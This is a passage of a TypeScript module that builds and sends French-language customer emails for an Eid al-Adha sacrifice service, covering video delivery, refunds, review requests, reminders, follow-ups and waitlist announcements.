        <p style="margin:0;color:#5C5347;font-size:13px;line-height:1.6;">
          ${
            isMulti
              ? t("Pensez à télécharger les vidéos sur votre téléphone ou ordinateur pour les conserver durablement.")
              : t("Pensez à télécharger la vidéo sur votre téléphone ou ordinateur pour la conserver durablement.")
          }
        </p>
      </td></tr>
    </table>

    <p style="margin:0;color:#5C5347;font-size:14px;text-align:center;line-height:1.7;">
      ${isMulti ? t("Qu'Allah accepte vos sacrifices.") : t("Qu'Allah accepte votre sacrifice.")}<br>
      <em style="color:#B8860B;font-family:Georgia,serif;">${t("Aïd Moubarak de toute l'équipe Qurbaniya.")}</em>
    </p>
  `, order.email, locale);

  const subject = isMulti
    ? t("📹 Vos {n} vidéos de sacrifice sont prêtes — Qurbaniya", { n: videos.length })
    : t("📹 Votre vidéo de sacrifice est prête — Qurbaniya");

  const result = await sendEmail({
    from: FROM,
    to: order.email,
    headers: unsubscribeHeaders(order.email),
    subject,
    html,
  });

  console.log("Email video delivery sent:", result.data?.id ?? "ok");
  return result;
}

/* ═══════════════════════════════════════════
   EMAIL 5 bis — VIDÉO AU BÉNÉFICIAIRE D'UN CADEAU
   ═══════════════════════════════════════════ */
export async function sendGiftVideoDelivery(
  order: Order & { recipient_email: string },
  videos: Array<{ niyyah: string; url: string }>
) {
  const locale = orderLocale(order);
  const t = getEmailT(locale);
  const isMulti = videos.length > 1;
  const recipName = order.recipient_name?.trim() || "Salam";

  const html = emailLayout(
    `
    <h1 style="color:#1A1A18;font-size:24px;margin:0 0 8px;font-weight:bold;text-align:center;font-family:Georgia,serif;">
      ${isMulti ? t("Vos vidéos sont prêtes, {name}", { name: esc(recipName) }) : t("Votre vidéo est prête, {name}", { name: esc(recipName) })}
    </h1>
    <p style="text-align:center;margin:0 0 24px;color:#B8860B;font-size:15px;font-style:italic;font-family:Georgia,serif;">
      ${t("Taqabbal Allahou minna wa minkoum")}
    </p>
    <p style="margin:0 0 24px;color:#5C5347;font-size:15px;line-height:1.7;text-align:center;">
      ${t(
        isMulti
          ? "Les {n} sacrifices que {buyer} vous a offerts pour l'Aïd al-Adha {year} ont été accomplis."
          : "Le sacrifice que {buyer} vous a offert pour l'Aïd al-Adha {year} a été accompli.",
        {
          n: videos.length,
          buyer: `<strong>${esc(order.prenom)} ${esc(order.nom)}</strong>`,
          year: order.season,
        }
      )}
    </p>
    ${videoButtons(videos, locale)}
    <p style="margin:0;color:#5C5347;font-size:13px;line-height:1.6;text-align:center;">
      ${
        isMulti
          ? t("Ces liens restent valables 90 jours : pensez à télécharger les vidéos pour les conserver.")
          : t("Ce lien reste valable 90 jours : pensez à télécharger la vidéo pour la conserver.")
      }
    </p>
  `,
    order.recipient_email,
    locale,
    t("Vous recevez cet email car {name} vous a offert un sacrifice sur qurbaniya.fr", {
      name: esc(order.prenom),
    })
  );

  return sendEmail({
    from: FROM,
    to: order.recipient_email,
    headers: unsubscribeHeaders(order.recipient_email),
    subject: isMulti
      ? t("📹 Les vidéos des sacrifices offerts par {name} sont prêtes", { name: order.prenom })
      : t("📹 La vidéo du sacrifice offert par {name} est prête", { name: order.prenom }),
    html,
  });
}

/* ═══════════════════════════════════════════
   EMAIL 9 — REMBOURSEMENT INTÉGRAL
   ═══════════════════════════════════════════ */
export async function sendRefundConfirmation(order: Order) {
  const locale = orderLocale(order);
  const t = getEmailT(locale);
  const ref = orderRef(order);
  const total = order.amount * (order.quantity ?? 1) - (order.discount_amount ?? 0);
  const amount = money(total, locale);
  const isMulti = (order.quantity ?? 1) > 1;

  // Remboursement accordé après la vidéo (geste du SAV) : le sacrifice a bien
  // eu lieu, ne pas écrire le contraire.
  const cancelled = !order.video_sent;
  const recipient = order.recipient_name?.trim() || t("le bénéficiaire");

  const html = emailLayout(
    `
    <h1 style="color:#1A1A18;font-size:24px;margin:0 0 20px;font-weight:bold;text-align:center;font-family:Georgia,serif;">
      ${t("Votre commande est remboursée")}
    </h1>
    <p style="margin:0 0 16px;color:#5C5347;font-size:15px;line-height:1.7;">
      ${t("Salam aleykoum {name},", { name: esc(order.prenom) })}
    </p>
    <p style="margin:0 0 24px;color:#5C5347;font-size:15px;line-height:1.7;">
      ${
        cancelled
          ? t(
              isMulti
                ? "Votre commande est annulée et intégralement remboursée. Les sacrifices prévus ne seront donc pas accomplis."
                : "Votre commande est annulée et intégralement remboursée. Le sacrifice prévu ne sera donc pas accompli."
            )
          : t("Votre commande est intégralement remboursée.")
      }
    </p>
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#FDF6E3;border-radius:8px;margin:0 0 24px;">
      <tr>
        <td style="padding:16px 20px 6px;color:#8C8279;font-size:14px;">${t("Commande")}</td>
        <td style="padding:16px 20px 6px;color:#1A1A18;font-size:14px;font-weight:bold;text-align:right;white-space:nowrap;">${ref}</td>
      </tr>
      <tr>
        <td style="padding:6px 20px 16px;color:#8C8279;font-size:14px;">${t("Montant remboursé")}</td>
        <td style="padding:6px 20px 16px;color:#1A1A18;font-size:14px;font-weight:bold;text-align:right;white-space:nowrap;">${amount}</td>
      </tr>
    </table>
    <p style="margin:0 0 16px;color:#5C5347;font-size:15px;line-height:1.7;">
      ${t("Le remboursement est effectué sur le moyen de paiement utilisé lors de la commande. Il apparaît en général sur votre compte sous 5 à 10 jours ouvrés, selon votre banque.")}
    </p>
    ${
      cancelled && shouldNotifyRecipient(order)
        ? `<p style="margin:0 0 16px;color:#5C5347;font-size:15px;line-height:1.7;">
      ${t("Nous n'avons pas informé {name} de cette annulation : nous vous laissons le soin de le faire.", { name: esc(recipient) })}
    </p>`
        : ""
    }
    <p style="margin:0 0 24px;color:#5C5347;font-size:15px;line-height:1.7;">
      ${t("Si vous n'êtes pas à l'origine de cette demande ou si vous avez une question, écrivez-nous à")} <a href="mailto:${SUPPORT_EMAIL}" style="color:#1B4332;font-weight:bold;">${SUPPORT_EMAIL}</a>
      ${t("ou sur")} <a href="${WHATSAPP_LINK}" style="color:#1B4332;font-weight:bold;">WhatsApp</a>.
    </p>
    <p style="margin:0;color:#5C5347;font-size:15px;line-height:1.7;">
      ${t("L'équipe Qurbaniya")}
    </p>
  `,
    order.email,
    locale
  );

  return sendEmail({
    from: FROM,
    to: order.email,
    headers: unsubscribeHeaders(order.email),
    subject: t("Votre commande {ref} est remboursée", { ref }),
    html,
  });
}

/* ═══════════════════════════════════════════
   EMAIL 6 — DEMANDE D'AVIS GOOGLE (J+3 post-vidéo)
   ═══════════════════════════════════════════ */
const GOOGLE_REVIEW_URL = "https://g.page/r/CQT3MFQZ9CcfEBM/review";

export async function sendReviewRequest(order: Order) {
  if (await isUnsubscribed(order.email)) {
    console.log("Skip review request — unsubscribed:", order.email);
    return null;
  }
  const locale = orderLocale(order);
  const t = getEmailT(locale);
  const html = emailLayout(`
    <div style="text-align:center;margin:0 0 20px;">
      <span style="font-size:48px;">⭐</span>
    </div>

    <h1 style="color:#1A1A18;font-size:24px;margin:0 0 12px;font-weight:bold;text-align:center;font-family:Georgia,serif;">
      ${t("Comment s'est passée votre expérience, {name} ?", { name: esc(order.prenom) })}
    </h1>

    <p style="margin:0 0 24px;color:#5C5347;font-size:15px;line-height:1.7;text-align:center;">
      ${t("Quelques jours après votre Aïd al-Adha, nous serions très reconnaissants si vous pouviez partager votre ressenti sur Google. Cela aide d'autres familles à trouver un service de confiance — et nous aide énormément à progresser.")}
    </p>

    ${goldButton(t("⭐ LAISSER UN AVIS GOOGLE"), GOOGLE_REVIEW_URL)}

    <p style="margin:0 0 24px;color:#5C5347;font-size:14px;text-align:center;line-height:1.6;">
      <strong style="color:#1A1A18;">${t("2 minutes suffisent.")}</strong> ${t("Que vous ayez quelque chose à dire de positif ou une critique constructive, votre avis compte.")}
    </p>

    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#F7F3ED;border-radius:8px;margin:0 0 24px;">
      <tr><td style="padding:16px 20px;text-align:center;">
        <p style="margin:0;color:#5C5347;font-size:13px;line-height:1.6;">
          ${t("Pas le temps pour Google ? Répondez simplement à cet email avec quelques mots — ça nous touche aussi.")}
        </p>
      </td></tr>
    </table>

    <p style="margin:0;color:#5C5347;font-size:14px;text-align:center;line-height:1.7;">
      ${t("Encore merci pour votre confiance.")}<br>
      <em style="color:#B8860B;font-family:Georgia,serif;">${t("L'équipe Qurbaniya.")}</em>
    </p>
  `, order.email, locale);

  const result = await sendEmail({
    from: FROM,
    to: order.email,
    headers: unsubscribeHeaders(order.email),
    subject: t("⭐ Un retour rapide sur votre Aïd {year} ? — Qurbaniya", { year: AID_YEAR }),
    html,
    replyTo: SUPPORT_EMAIL,
  });

  console.log("Email review request sent:", result.data?.id ?? "ok");
  return result;
}

/* ═══════════════════════════════════════════
   EMAIL 8 — RAPPEL J-7 (sacrifice imminent)
   ═══════════════════════════════════════════ */
export async function sendAidReminder(order: Order) {
  const locale = orderLocale(order);
  const t = getEmailT(locale);
  const aidLong = aidLabel(locale, "long");
  const aidShort = aidLabel(locale, "short");
  const reminderIntro = {
    pour_moi: "Votre sacrifice <strong>pour vous-même</strong> au nom de {name} est confirmé — référence <strong>{ref}</strong>.",
    famille: "Votre sacrifice <strong>pour votre famille</strong> au nom de {name} est confirmé — référence <strong>{ref}</strong>.",
    sadaqa: "Votre sacrifice <strong>en sadaqa</strong> au nom de {name} est confirmé — référence <strong>{ref}</strong>.",
  } as const;

  // ─── Multi-mouton handling (aligné sur sendOrderConfirmation) ──────────
  // Avant ce fix, sendAidReminder ignorait quantity/sacrifices[] et envoyait
  // toujours un récap mono-mouton avec une seule niyyah, même pour les
  // commandes qty>1 — soit potentiellement plusieurs dizaines de clients
  // recevant un rappel J-X incomplet.
  const qty = order.quantity ?? 1;
  const sacrificesList =
    Array.isArray(order.sacrifices) && order.sacrifices.length > 0
      ? order.sacrifices
      : [{ niyyah: order.niyyah, intention: order.intention }];

  const introSentence =
    qty === 1
      ? t(order.is_gift && order.intention === "pour_moi" ? "Votre sacrifice au nom de {name} est confirmé — référence <strong>{ref}</strong>." : reminderIntro[order.intention], {
          name: `<strong style="color:#1A1A18;font-family:Georgia,serif;font-style:italic;">${esc(order.niyyah)}</strong>`,
          ref: orderRef(order),
        })
      : t("Vos <strong>{n} sacrifices</strong> sont confirmés — référence <strong>{ref}</strong>.", { n: qty, ref: orderRef(order) });

  const niyyahsBlock =
    qty === 1
      ? `<strong>${t("Niyyah&nbsp;:")}</strong> <span style="font-family:Georgia,serif;font-style:italic;">${esc(order.niyyah)}</span><br>`
      : sacrificesList
          .map(
            (s, i) =>
              `<strong>${t("{nth} sacrifice&nbsp;:", { nth: ordinal(i + 1, locale) })}</strong> <span style="color:#5C5347;">${t(intentionLabel(s.intention, order.is_gift))}</span> · <span style="font-family:Georgia,serif;font-style:italic;color:#B8860B;font-weight:bold;">${esc(s.niyyah)}</span><br>`
          )
          .join("");

  const giftLine =
    order.is_gift && order.recipient_name
      ? `<strong>${t("Offert à&nbsp;:")}</strong> 🎁 ${esc(order.recipient_name)}<br>`
      : "";

  const html = emailLayout(`
    <div style="text-align:center;margin:0 0 20px;">
      <span style="font-size:48px;">🐑</span>
    </div>

    <h1 style="color:#1A1A18;font-size:26px;margin:0 0 12px;font-weight:bold;text-align:center;font-family:Georgia,serif;">
      ${qty > 1 ? t("{name}, vos sacrifices approchent", { name: esc(order.prenom) }) : t("{name}, votre sacrifice approche", { name: esc(order.prenom) })}
    </h1>

    <p style="margin:0 0 24px;color:#5C5347;font-size:15px;line-height:1.7;text-align:center;">
      ${t("L'Aïd al-Adha sera célébré le {date}, in sha Allah.", { date: `<strong style="color:#1A1A18;">${aidLong}</strong>` })} ${introSentence}
    </p>

    <!-- Récap commande -->
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#F7F3ED;border:1px solid #EFE9DF;border-radius:12px;margin:0 0 28px;">
      <tr><td style="padding:20px 24px;">
        <p style="margin:0 0 6px;color:#B8860B;font-size:11px;font-weight:bold;text-transform:uppercase;letter-spacing:1.5px;">${t("Récapitulatif")}</p>
        <p style="margin:0;color:#1A1A18;font-size:14px;line-height:1.8;">
          <strong>${t("Référence&nbsp;:")}</strong> ${orderRef(order)}<br>
          ${qty > 1 ? `<strong>${t("Nombre de moutons&nbsp;:")}</strong> ${qty}<br>` : ""}
          ${niyyahsBlock}
          ${giftLine}
          <strong>${t("Date du sacrifice&nbsp;:")}</strong> ${aidLong}
        </p>
      </td></tr>
    </table>

    <!-- Où arrivera la vidéo -->
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#E8F0EB;border-left:4px solid #2D6A4F;border-radius:0 8px 8px 0;margin:0 0 24px;">
      <tr><td style="padding:20px 22px;">
        <p style="margin:0 0 8px;color:#1B4332;font-size:15px;font-weight:bold;">
          📩 ${t("Où recevrez-vous votre vidéo ?")}
        </p>
        <p style="margin:0 0 4px;color:#1B4332;font-size:13px;line-height:1.6;">
          ${t("La vidéo nominative de votre sacrifice vous sera envoyée à cette adresse email une fois le sacrifice accompli — nous visons le {date} (jour de l'Aïd), et au plus tard durant les 3 jours de l'Aïd selon la zone. Pensez à regarder dans vos courriers indésirables.", { date: aidShort })}</p>
${order.whatsapp_consent ? `
        <p style="margin:8px 0 0;color:#1B4332;font-size:13px;line-height:1.6;">
          ${t("Quand c'est possible, nous l'envoyons aussi sur WhatsApp à ce numéro&nbsp;:")}
        </p>
        <p style="margin:8px 0 0;color:#1A1A18;font-size:15px;font-weight:bold;font-family:monospace;">
          <span dir="ltr">${order.telephone || "—"}</span>
        </p>
        <p style="margin:8px 0 0;color:#1B4332;font-size:12px;line-height:1.6;">
          ${t("Si ce numéro est incorrect ou si vous préférez un autre, répondez simplement à cet email avec le bon numéro.")}
        </p>
        ` : ""}
      </td></tr>
    </table>

    <!-- Étapes restantes -->
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="margin:0 0 24px;">
      ${stepItem("1", t("Jour de l'Aïd — {date}", { date: aidShort }), qty > 1 ? t("Le cheikh effectue vos {n} sacrifices en votre nom, dans le respect total de la Sunnah.", { n: qty }) : t("Le cheikh effectue le sacrifice en votre nom, dans le respect total de la Sunnah."))}
      ${stepItem("2", qty > 1 ? t("Vidéos nominatives") : t("Vidéo nominative"), qty > 1 ? t("Vous recevez vos {n} vidéos par email une fois les sacrifices accomplis — le jour de l'Aïd, jusqu'aux 3 jours de l'Aïd selon la zone. Aucune action à faire de votre côté.", { n: qty }) : t("Vous la recevez par email une fois le sacrifice accompli — le jour de l'Aïd, jusqu'aux 3 jours de l'Aïd selon la zone. Aucune action à faire de votre côté."))}
    </table>

    <p style="margin:24px 0 0;color:#5C5347;font-size:14px;line-height:1.6;text-align:center;">
      ${t("Pour toute question&nbsp;:")}
      <a href="mailto:${SUPPORT_EMAIL}" style="color:#1B4332;font-weight:bold;text-decoration:none;">${SUPPORT_EMAIL}</a>
      <span style="color:#8C8279;">&nbsp;·&nbsp;</span>
      <a href="${WHATSAPP_LINK}" style="color:#1B4332;font-weight:bold;text-decoration:none;">WhatsApp</a>
    </p>

    <p style="margin:24px 0 0;color:#B8860B;font-size:14px;font-style:italic;text-align:center;font-family:Georgia,serif;">
      ${qty > 1 ? t("Qu'Allah accepte vos sacrifices.") : t("Qu'Allah accepte votre sacrifice.")}
    </p>
  `, order.email, locale);

  const result = await sendEmail({
    from: FROM,
    to: order.email,
    headers: unsubscribeHeaders(order.email),
    subject: qty > 1
      ? t("🐑 {name}, vos {n} sacrifices du {date} approchent", { name: order.prenom, n: qty, date: aidShort })
      : t("🐑 {name}, votre sacrifice du {date} approche", { name: order.prenom, date: aidShort }),
    html,
    replyTo: SUPPORT_EMAIL,
  });

  console.log("Email aid reminder sent:", order.email, result.data?.id ?? "ok");
  return result;
}

/* ═══════════════════════════════════════════
   EMAILS DE SUIVI — envoyés depuis /admin/messages
   ═══════════════════════════════════════════ */
type OrderMessageCopy = {
  subject: string;
  title: string;
  paragraphs: string[];
  /** Encadré : ce que le client doit faire ou savoir. */
  note: string;
  showNames: boolean;
  step: number;
};

function orderMessageCopy(order: Order, kind: OrderMessageKind, locale: Locale): OrderMessageCopy {
  const t = getEmailT(locale);
  const multi = (order.quantity ?? 1) > 1;
  const name = order.prenom;
  const date = aidLabel(locale, "long");
  switch (kind) {
    case "verification-nom":
      return {
        subject: multi
          ? t("{name}, vérifiez les noms de vos sacrifices", { name })
          : t("{name}, vérifiez le nom de votre sacrifice", { name }),
        title: multi ? t("Les noms sont-ils bien écrits ?") : t("Le nom est-il bien écrit ?"),
        paragraphs: [
          multi
            ? t("Voici les noms enregistrés pour votre commande. Ce sont eux que le cheikh prononcera au moment de chaque sacrifice.")
            : t("Voici le nom enregistré pour votre commande. C'est lui que le cheikh prononcera au moment du sacrifice."),
          t("Si tout est juste, vous n'avez rien à faire."),
        ],
        note: t("Une erreur ? Répondez à cet email dès que possible, avec la bonne orthographe."),
        showNames: true,
        step: 1,
      };
    case "date-confirmee":
      return {
        subject: t("La date de l'Aïd al-Adha est confirmée : {date}", { date: aidLabel(locale, "weekday") }),
        title: t("La date est confirmée"),
        paragraphs: [
          t("L'Aïd al-Adha aura lieu le {date}, in sha Allah.", { date: `<strong>${date}</strong>` }),
          t("Votre commande est bien enregistrée. Vous n'avez rien à faire d'ici là."),
        ],
        note: t("Vous recevrez votre vidéo à cette adresse une fois le sacrifice accompli. Nous visons le jour de l'Aïd, et au plus tard durant les 3 jours de l'Aïd selon la zone."),
        showNames: false,
        step: 2,
      };
    case "debut-sacrifices":
      return {
        subject: t("Les sacrifices ont commencé à Madagascar"),
        title: t("Les sacrifices ont commencé"),
        paragraphs: [
          t("Aïd Moubarak, {name}. Notre équipe a commencé les sacrifices à Madagascar.", { name: esc(name) }),
          multi
            ? t("Ils se font l'un après l'autre, chacun avec son nom : les vôtres sont peut-être encore à venir.")
            : t("Ils se font l'un après l'autre, chacun avec son nom : le vôtre est peut-être encore à venir."),
        ],
        note: t("Vous recevrez votre vidéo à cette adresse une fois le sacrifice accompli. Nous visons le jour de l'Aïd, et au plus tard durant les 3 jours de l'Aïd selon la zone."),
        showNames: false,
        step: 2,
      };
    case "video-en-attente":
      return {
        subject: t("Votre vidéo n'est pas encore partie : où en sommes-nous"),
        title: t("Votre vidéo n'est pas encore partie"),
        paragraphs: [
          t("Salam alaykoum {name},", { name: esc(name) }),
          t("Nous ne vous avons pas encore envoyé la vidéo de votre commande. Notre équipe s'en occupe, et vous la recevrez à cette adresse."),
        ],
        note: t("Si une vidéo manque toujours le {date}, écrivez-nous : nous vous remboursons intégralement le mouton concerné.", {
          date: aidLabel(locale, "full", VIDEO_GUARANTEE_DAYS),
        }),
        showNames: false,
        step: 3,
      };
  }
}

export type OrderMessageVariant = 1 | 2 | 3;

/** Objet et HTML du message, sans envoi (sert aussi à l'aperçu admin). */
export function orderMessageEmail(
  order: Order,
  kind: OrderMessageKind,
  variant: OrderMessageVariant = 2
): { subject: string; html: string } {
  const locale = orderLocale(order);
  const t = getEmailT(locale);
  const copy = orderMessageCopy(order, kind, locale);
  const qty = order.quantity ?? 1;
  const sacrifices = expandOrderToSacrifices(order);
  const trackingUrl = localeUrl(`/ma-commande/${order.id}`, locale);

  const names = copy.showNames
    ? sacrifices
        .map((s, i) =>
          variant === 1
            ? `<p style="margin:0 0 6px;color:#1A1A18;font-size:17px;">${qty > 1 ? `${i + 1}. ` : ""}<strong>${esc(s.niyyah)}</strong></p>`
            : `<tr><td style="padding:14px 20px;${i > 0 ? "border-top:1px solid #E5DCC9;" : ""}">
          <p style="margin:0 0 2px;color:#8C8279;font-size:12px;">${qty > 1 ? t("{nth} sacrifice — au nom de", { nth: ordinal(i + 1, locale) }) : t("Sacrifice au nom de")}</p>
          <p style="margin:0;color:#1A1A18;font-size:20px;font-weight:bold;font-family:Georgia,serif;">${esc(s.niyyah)}</p>
        </td></tr>`
        )
        .join("")
    : "";
  const namesBlock = !names
    ? ""
    : variant === 1
      ? `<div style="margin:0 0 20px;">${names}</div>`
      : `<table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#F7F3ED;border:1px solid #E5DCC9;border-radius:12px;margin:0 0 20px;">${names}</table>`;

  const [first, ...rest] = copy.paragraphs;
  const p = (text: string) =>
    `<p style="margin:0 0 18px;color:#1A1A18;font-size:16px;line-height:1.7;">${text}</p>`;
  const steps = [t("Commande"), t("Nom à vérifier"), t("Jour de l'Aïd"), t("Vidéo")];
  const progress = `<table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="margin:0 0 28px;"><tr>${steps
    .map(
      (label, i) => `<td width="25%" align="center" style="border-top:4px solid ${i <= copy.step ? "#2D6A4F" : "#E5DCC9"};padding-top:8px;color:${i === copy.step ? "#1B4332" : "#8C8279"};font-size:12px;${i === copy.step ? "font-weight:bold;" : ""}">${label}</td>`
    )
    .join("")}</tr></table>`;

  const html = emailLayout(
    `
    ${variant === 3 ? progress : ""}
    <h1 style="margin:0 0 18px;color:#1A1A18;font-size:${variant === 1 ? 22 : 26}px;font-family:Georgia,serif;line-height:1.3;">${copy.title}</h1>
    ${p(first)}
    ${namesBlock}
    ${rest.map(p).join("")}
    ${
      variant === 1
        ? p(copy.note)
        : `<table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#E8F0EB;border-radius:12px;margin:0 0 8px;">
      <tr><td style="padding:16px 20px;color:#1B4332;font-size:15px;line-height:1.6;">${copy.note}</td></tr>
    </table>`
    }
    ${
      variant === 1
        ? p(`<a href="${trackingUrl}" style="color:#1B4332;font-weight:bold;">${t("Suivre ma commande")}</a>`)
        : goldButton(t("Suivre ma commande"), trackingUrl)
    }
    <p style="margin:0;color:#5C5347;font-size:14px;line-height:1.7;">
      ${t("Commande")} ${orderRef(order)}<br>${t("L'équipe Qurbaniya")}
    </p>`,
    order.email,
    locale
  );
  return { subject: copy.subject, html };
}

/**
 * Message lié à une commande payée : il part même si l'adresse s'est
 * désinscrite des emails promotionnels.
 */
export async function sendOrderMessage(order: Order, kind: OrderMessageKind, to: string = order.email) {
  const { subject, html } = orderMessageEmail(order, kind);
  return sendEmail({ from: FROM, to, headers: unsubscribeHeaders(to), subject, html });
}

/* ═══════════════════════════════════════════
   EMAIL 7 — ANNONCE D'OUVERTURE ET RAPPELS DE L'ÉDITION
   ═══════════════════════════════════════════ */
// Envoyés depuis /admin/waitlist aux inscrits de la liste d'attente puis aux
// clients des éditions précédentes : ouverture, puis rappels. Messages
// d'information : aucune offre, et pour seule échéance la vraie clôture. Renvoie null si l'adresse s'est désinscrite.
type AnnouncementParams = {
  kind: AnnouncementKind;
  email: string;
  prenom: string;
  audience: "waitlist" | "clients";
  totalSlots: number;
  locale?: Locale;
};

type AnnouncementCopy = { subject: string; title: string; intro: string; dateToConfirm: boolean };

function announcementCopy(
  kind: AnnouncementKind,
  audience: "waitlist" | "clients",
  locale: Locale
): AnnouncementCopy {
  const t = getEmailT(locale);
  const year = AID_YEAR;
  const date = aidLabel(locale, "long");
  const cutoff = orderCutoffLabel(locale);
  const reason =
    audience === "waitlist"
      ? t("Vous nous aviez demandé de vous prévenir pour le sacrifice de l'Aïd al-Adha.")
      : t("Vous nous avez confié votre sacrifice lors d'une précédente édition.");
  switch (kind) {
    case "ouverture":
      return {
        subject: t("Les réservations pour l'Aïd al-Adha {year} sont ouvertes", { year }),
        title: t("Les réservations pour l'Aïd al-Adha {year} sont ouvertes", { year }),
        intro:
          audience === "waitlist"
            ? t("Vous nous aviez demandé de vous prévenir à l'ouverture des réservations pour l'Aïd al-Adha {year}. Elles sont ouvertes.", { year })
            : t("Vous nous avez confié votre sacrifice lors d'une précédente édition. Nous vous informons que les réservations pour l'Aïd al-Adha {year} sont ouvertes.", { year }),
        dateToConfirm: true,
      };
    case "rappel-j30":
      return {
        subject: t("L'Aïd al-Adha est prévu le {date} : votre sacrifice", { date: aidLabel(locale, "short") }),
        title: t("L'Aïd al-Adha {year} approche", { year }),
        intro: `${reason} ${t("L'Aïd al-Adha est prévu le {date}, et vous pouvez dès maintenant réserver votre sacrifice.", { date })}`,
        dateToConfirm: true,
      };
    case "rappel-j10":
      return {
        subject: t("Aïd al-Adha {year} : pensez à votre sacrifice", { year }),
        title: t("L'Aïd al-Adha est dans quelques jours"),
        intro: `${reason} ${t("Si vous souhaitez nous le confier cette année, les réservations sont ouvertes jusqu'à {cutoff}, dans la limite des moutons disponibles.", { cutoff })}`,
        dateToConfirm: true,
      };
    // La date est confirmée au début du mois, une dizaine de jours avant.
    case "rappel-j3":
      return {
        subject: t("Aïd al-Adha {year} : dernier rappel pour votre sacrifice", { year }),
        title: t("Les réservations se terminent bientôt"),
        intro: `${reason} ${t("Les réservations se terminent {cutoff}, dans la limite des moutons disponibles. Ceci est notre dernier rappel pour cette édition.", { cutoff })}`,
        dateToConfirm: false,
      };
  }
}

/** Objet et HTML du message, sans envoi (sert aussi à l'aperçu admin). */
export function announcementEmail(params: AnnouncementParams): {
  subject: string;
  html: string;
} {
  const { kind, email, prenom, audience, totalSlots, locale = "fr" } = params;
  const t = getEmailT(locale);
  const { subject, title, intro, dateToConfirm } = announcementCopy(kind, audience, locale);
  // Lien suivi : la commande garde l'email d'où elle vient (lib/traffic-source).
  const orderUrl = `${localeUrl("/commander", locale)}?utm_source=email&amp;utm_campaign=${campaignKey(kind)}`;

  const greeting = prenom.trim()
    ? t("Salam alaykoum {name},", { name: esc(prenom.trim()) })
    : t("Salam alaykoum,");
  const footerNote =
    audience === "waitlist"
      ? t("Vous recevez cet email car vous vous êtes inscrit(e) sur la liste d'attente de qurbaniya.fr")
      : t("Vous recevez cet email car vous avez commandé sur qurbaniya.fr");

  const row = (label: string, value: string) => `
      <tr>
        <td style="color:#5C5347;font-size:14px;padding:6px 0;">${label}</td>
        <td style="color:#1A1A18;font-size:14px;padding:6px 0;text-align:right;font-weight:bold;">${value}</td>
      </tr>`;

  const html = emailLayout(
    `
    <h1 style="margin:0 0 20px;color:#1A1A18;font-size:24px;font-family:Georgia,serif;line-height:1.3;">
      ${title}
    </h1>
    <p style="margin:0 0 14px;color:#1A1A18;">${greeting}</p>
    <p style="margin:0 0 24px;color:#1A1A18;">${intro}</p>

    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#F7F3ED;border-radius:12px;margin:0 0 8px;">
      <tr><td style="padding:18px 22px;">
        <table role="presentation" width="100%" cellpadding="0" cellspacing="0">
          ${row(dateToConfirm ? t("Date prévue, à confirmer") : t("Date du sacrifice"), aidLabel(locale, "long"))}
          ${row(t("Prix par mouton"), t("{price}€ tout inclus", { price: PRICE_AMOUNT }))}
          ${kind === "ouverture" && totalSlots > 0 ? row(t("Moutons proposés cette année"), String(totalSlots)) : ""}
        </table>
      </td></tr>
    </table>

    <p style="margin:20px 0 0;color:#5C5347;font-size:14px;line-height:1.7;">
      ${t("Comme chaque année, le sacrifice est accompli en votre nom à Madagascar, vous recevez une vidéo nominative et la viande est distribuée aux familles dans le besoin.")}
    </p>
    <p style="margin:14px 0 0;color:#5C5347;font-size:14px;line-height:1.7;">
      ${t("Vous pouvez réserver jusqu'à {max} moutons en une seule commande, chacun au nom de la personne de votre choix.", { max: MAX_QUANTITY_PER_ORDER })}
    </p>

    ${goldButton(t("Réserver mon sacrifice"), orderUrl)}

    <p style="margin:0;color:#5C5347;font-size:13px;text-align:center;line-height:1.7;font-style:italic;font-family:Georgia,serif;">
      ${t("Qu'Allah accepte de vous et de nous — L'équipe Qurbaniya.")}
    </p>
  `,
    email,
    locale,
    footerNote
  );

  return { subject, html };
}

export async function sendAnnouncement(params: AnnouncementParams) {
  const { email } = params;
  if (await isUnsubscribed(email)) {
    console.log("Skip announcement — unsubscribed:", email);
    return null;
  }

  const { subject, html } = announcementEmail(params);
  const result = await sendEmail({
    from: FROM,
    to: email,
    headers: unsubscribeHeaders(email),
    subject,
    html,
  });

  console.log("Email announcement sent:", result.data?.id ?? "ok");
  return result;
}

/* ═══════════════════════════════════════════
   EMAIL 8 — CONFIRMATION D'INSCRIPTION À LA LISTE D'ATTENTE
   ═══════════════════════════════════════════ */
/**
 * L'inscription est publique : n'importe qui peut saisir l'adresse d'un tiers.
 * Le prénom n'est donc repris que s'il ressemble à un prénom, pour qu'on ne
 * puisse pas faire envoyer un message ou un lien de son choix.
 */
function safeFirstName(value: string): string {
  const name = value.trim();
  return /^[\p{L}\p{M}' ’-]{1,30}$/u.test(name) ? name : "";
}

/** Envoyé une seule fois, juste après l'inscription. Null si désinscrit. */
export async function sendWaitlistConfirmation(params: {
  email: string;
  prenom: string;
  /** Édition visée par l'inscription. */
  year: number;
  /** Vrai si cette édition est celle en cours, pas encore ouverte. */
  upcoming: boolean;
  locale?: Locale;
}) {
  const { email, prenom, year, upcoming, locale = "fr" } = params;
  const t = getEmailT(locale);
  if (await isUnsubscribed(email)) return null;

  const name = safeFirstName(prenom);
  const row = (label: string, value: string) => `
      <tr>
        <td style="color:#5C5347;font-size:14px;padding:6px 0;">${label}</td>
        <td style="color:#1A1A18;font-size:14px;padding:6px 0;text-align:right;font-weight:bold;">${value}</td>
      </tr>`;

  const html = emailLayout(
    `
    <h1 style="margin:0 0 20px;color:#1A1A18;font-size:24px;font-family:Georgia,serif;line-height:1.3;">
      ${t("Votre inscription est enregistrée")}
    </h1>
    <p style="margin:0 0 14px;color:#1A1A18;">${name ? t("Salam alaykoum {name},", { name: esc(name) }) : t("Salam alaykoum,")}</p>
    <p style="margin:0 0 24px;color:#1A1A18;">
      ${t("Vous êtes sur la liste d'attente pour l'Aïd al-Adha {year}. Nous vous écrirons à cette adresse dès que vous pourrez réserver. L'inscription est gratuite et ne vous engage à rien.", { year })}
    </p>
    ${
      upcoming
